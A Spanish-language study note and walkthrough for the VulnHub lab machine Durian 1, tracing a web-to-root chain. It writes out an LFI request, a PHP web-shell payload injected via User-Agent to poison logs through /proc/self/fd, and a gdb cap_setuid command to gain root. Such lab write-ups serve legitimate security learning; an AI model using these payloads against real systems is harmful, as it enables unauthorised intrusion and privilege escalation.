---
tipo: fuente
autor: "VulnHub"
url: "https://www.vulnhub.com/entry/durian-1,553/"
formato: máquina
leido: 
aliases:
  - VulnHub Durian 1
  - Durian 1
tags:
  - dominio/web
  - plataforma/linux
---

# @vulnhub-durian1

## De qué va

Máquina **Durian 1** de VulnHub (Linux, Fácil). Cadena **web → root**: un **LFI** se escala a RCE por **`/proc/self/fd`** (variante de log poisoning), y el root es una **capability** `cap_setuid` sobre `gdb`.

## Cadena en una línea

`/cgi-data/getImage.php?file=` **LFI** → `/proc/net/tcp` revela puertos internos, `/proc/self/fd/N` da acceso a descriptores → **log poisoning vía `/proc/self/fd`** (payload en User-Agent + Intruder para hallar el `fd` correcto) → RCE → shell → `getcap -r /` → `gdb` con `cap_setuid` → `gdb` setuid(0) → `root`.

## Foothold — LFI → /proc/self/fd

> **Técnica:** [[MOC - File inclusion]] · [[Path traversal - matriz de referencia]] · [[LFI - de lectura a RCE]] · [[Enumeración por /proc (net/tcp, fd)]]
>
> 1. `getImage.php?file=/etc/passwd` → **LFI**. `/proc/net/tcp` lista puertos internos (hex→dec).
> 2. Los logs no son legibles directo, pero **`/proc/self/fd/N`** sí: con Burp Intruder barro `fd` 1–30 e inyecto `<?php system($_GET['cmd']); ?>` en el **User-Agent**; el `fd` que apunta al log ejecuta.
> 3. **Confirma:** `?file=/proc/self/fd/8&cmd=id` → reverse shell.

^foothold

## Root — capability cap_setuid en gdb

> **Técnica:** [[Enumeración de privesc Linux - matriz de referencia]] (capabilities) · [[Python SUID y setuid capability - matriz de referencia]]
>
> 1. `getcap -r / 2>/dev/null` → `gdb` con `cap_setuid+ep`.
> 2. ```bash
>    gdb -nx -ex 'python import os; os.setuid(0)' -ex '!bash' -ex quit
>    ```
> 3. **Confirma:** `whoami` → root; `/root/proof.txt`.

^root

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[LFI - de lectura a RCE]] · [[Python SUID y setuid capability - matriz de referencia]] (`probado:` → fecha real **solo si lo corrí**, `contexto: vulnhub-durian1`)
- [ ] Candidato a zettel: **LFI RCE vía `/proc/self/fd`** cuando no podés leer/escribir el log por ruta directa — inyectás en el request y buscás el fd. Enlace naranja arriba.
- [ ] Candidato a fila de matriz (`[[Enumeración de privesc Linux - matriz de referencia]]`): **capabilities** (`getcap`); `cap_setuid` sobre `gdb`/`python`/`perl` = root (GTFOBins).

## Notas

Dos técnicas de `/proc`. El LFI se escala por **`/proc/self/fd`** (los descriptores abiertos del proceso incluyen el log donde cae el User-Agent) — útil cuando `access.log` no es accesible por ruta. El root es **capabilities**, no SUID: `getcap` revela `cap_setuid` en `gdb` y de ahí `os.setuid(0)`.
